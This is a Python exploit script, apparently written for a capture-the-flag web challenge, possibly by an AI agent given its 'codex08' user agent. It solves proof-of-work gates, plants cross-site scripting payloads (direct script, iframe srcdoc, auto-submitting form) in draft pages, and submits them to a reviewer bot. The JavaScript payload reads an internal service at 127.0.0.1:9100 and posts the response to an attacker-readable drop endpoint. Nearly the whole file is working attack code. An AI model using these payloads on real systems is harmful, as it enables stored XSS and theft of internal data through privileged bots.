#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import html
import http.cookiejar
import json
import re
import ssl
import struct
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = "https://nhnc-whale.whale-tw.com"
CHALLENGE = "xdd"
CTX = ssl.create_default_context()
COOKIE_JAR = http.cookiejar.CookieJar()
OPENER = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(COOKIE_JAR),
    urllib.request.HTTPSHandler(context=CTX),
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


HTTP_OPENER = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=CTX))


def api(path: str, method: str = "GET", obj: dict | None = None, timeout: int = 30) -> tuple[int, dict, str]:
    data = None
    headers = {"User-Agent": "codex08-remote-reviewer-probe"}
    if obj is not None:
        data = json.dumps(obj).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000).decode("utf-8", "replace")


def http(url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 20) -> tuple[int, dict, bytes]:
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with HTTP_OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000)


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] != 0 for i in range(full)):
        return False
    rest = bits % 8
    return True if rest == 0 else (digest[full] >> (8 - rest)) == 0


def solve_pow(token: str, bits: int) -> dict:
    nonce = 0
    start = time.time()
    while True:
        digest = hashlib.sha256(f"{token}:{nonce}".encode()).digest()
        if has_leading_zero_bits(digest, bits):
            return {"token": token, "nonce": str(nonce), "attempts": nonce + 1, "seconds": time.time() - start, "digest_hex": digest.hex()}
        nonce += 1


def extract_urls(instance: dict) -> dict:
    urls = {}
    for item in instance.get("connections", []):
        if isinstance(item, dict) and isinstance(item.get("value"), str):
            urls[item.get("name") or item.get("label") or str(len(urls))] = item["value"]
    return urls


def start_instance() -> tuple[dict, dict]:
    status, _headers, body = api("/api/pow", "POST", {"challenge": CHALLENGE})
    if status != 200:
        raise RuntimeError(f"pow failed {status} {body[:200]}")
    challenge = json.loads(body)
    pow_solution = solve_pow(challenge["token"], int(challenge["difficulty_bits"]))
    status, _headers, body = api("/api/instances", "POST", {"challenge": CHALLENGE, "pow": {"token": pow_solution["token"], "nonce": pow_solution["nonce"]}}, timeout=180)
    if status != 200:
        raise RuntimeError(f"start failed {status} {body[:300]}")
    instance = json.loads(body)
    return instance, pow_solution


def stop_instance(instance: dict) -> dict:
    iid = instance.get("id")
    if not iid:
        return {"status": None, "body": "no instance id"}
    status, _headers, body = api("/api/instances/" + urllib.parse.quote(str(iid)), "DELETE", timeout=30)
    return {"status": status, "body": body[:1000]}


def create_raw_view(web: str, markup: str, label: str) -> str:
    name = b"''''" + struct.pack("<H", 0x1800)
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(name).encode(),
        b"memo=",
        b"slot=codex08-remote-review-" + urllib.parse.quote(label).encode(),
    ])
    status, headers, _body = http(web.rstrip("/") + "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {label}: {status} {loc}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def read_drop(web: str, slot: str) -> str:
    status, _headers, body = http(web.rstrip("/") + "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return f"HTTP {status}"
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def get_review_ticket(review: str) -> str:
    status, _headers, body = http(review.rstrip("/") + "/")
    if status != 200:
        raise RuntimeError(f"review GET failed {status}")
    text = body.decode("utf-8", "replace")
    m = re.search(r'name="ticket" value="([^"]+)"', text)
    if not m:
        raise RuntimeError("ticket missing")
    return html.unescape(m.group(1))


def solve_stamp(ticket: str, zeros: int = 5) -> str:
    target = "0" * zeros
    stamp = 0
    while True:
        s = str(stamp)
        if hashlib.sha256(f"{ticket}:{s}".encode()).hexdigest().startswith(target):
            return s
        stamp += 1


def submit_review(review: str, internal_url: str) -> dict:
    ticket = get_review_ticket(review)
    # Remote handout default is 5 leading hex zeroes.
    stamp = solve_stamp(ticket, 5)
    body = urllib.parse.urlencode({"ticket": ticket, "stamp": stamp, "url": internal_url}).encode()
    status, _headers, resp = http(review.rstrip("/") + "/", body, {"Content-Type": "application/x-www-form-urlencoded"}, timeout=30)
    return {"status": status, "body": resp.decode("utf-8", "replace")[:500], "stamp": stamp}


def js(slot: str, marker: str) -> str:
    return (
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={urllib.parse.quote(slot)}',{{method:'POST',body:{json.dumps(marker + ':')}+t}}))"
    )


def main() -> int:
    marker = "codex08r" + str(int(time.time()))
    report: dict = {"marker": marker, "results": []}
    instance = None
    try:
        instance, pow_solution = start_instance()
        urls = extract_urls(instance)
        web = urls.get("web") or urls.get("Web")
        review = urls.get("review") or urls.get("Review")
        if not web or not review:
            raise RuntimeError(f"missing urls {urls}")
        report["instance"] = instance
        report["pow_solution"] = {k: pow_solution[k] for k in ["attempts", "seconds", "digest_hex"]}
        report["urls"] = {"web": web, "review": review}
        cases = [
            ("direct-script", "codex08_remote_direct", lambda slot: f"<script>{js(slot, marker)}</script>"),
            ("srcdoc-script", "codex08_remote_srcdoc", lambda slot: '<iframe srcdoc="' + html.escape(f"<script>{js(slot, marker)}</script>", quote=True) + '"></iframe>'),
            ("autopost-form", "codex08_remote_autopost", lambda slot: f'<form method="post" action="/drop.php?slot={slot}"><input name=x value=auto><input type=submit autofocus></form>'),
        ]
        for label, slot, make_markup in cases:
            loc = create_raw_view(web, make_markup(slot), label)
            internal = "http://127.0.0.1:8080" + loc
            before = read_drop(web, slot)
            review_result = submit_review(review, internal)
            time.sleep(16)
            after = read_drop(web, slot)
            report["results"].append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review_result, "after": after})
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
    finally:
        if instance is not None:
            report["delete_response"] = stop_instance(instance)
        (ROOT / "28_remote_reviewer_payload_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
        lines = ["# remote reviewer payload probe", f"marker={marker}"]
        if "urls" in report:
            lines.append("urls=" + json.dumps(report["urls"], sort_keys=True))
        if "exception" in report:
            lines.append("exception=" + json.dumps(report["exception"], sort_keys=True))
        for row in report.get("results", []):
            lines.append(f"{row['label']}: review_status={row['review']['status']} after={row['after']!r}")
        lines.append("delete=" + json.dumps(report.get("delete_response"), sort_keys=True))
        (ROOT / "28_remote_reviewer_payload_probe.out").write_text("\n".join(lines) + "\n")
        print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
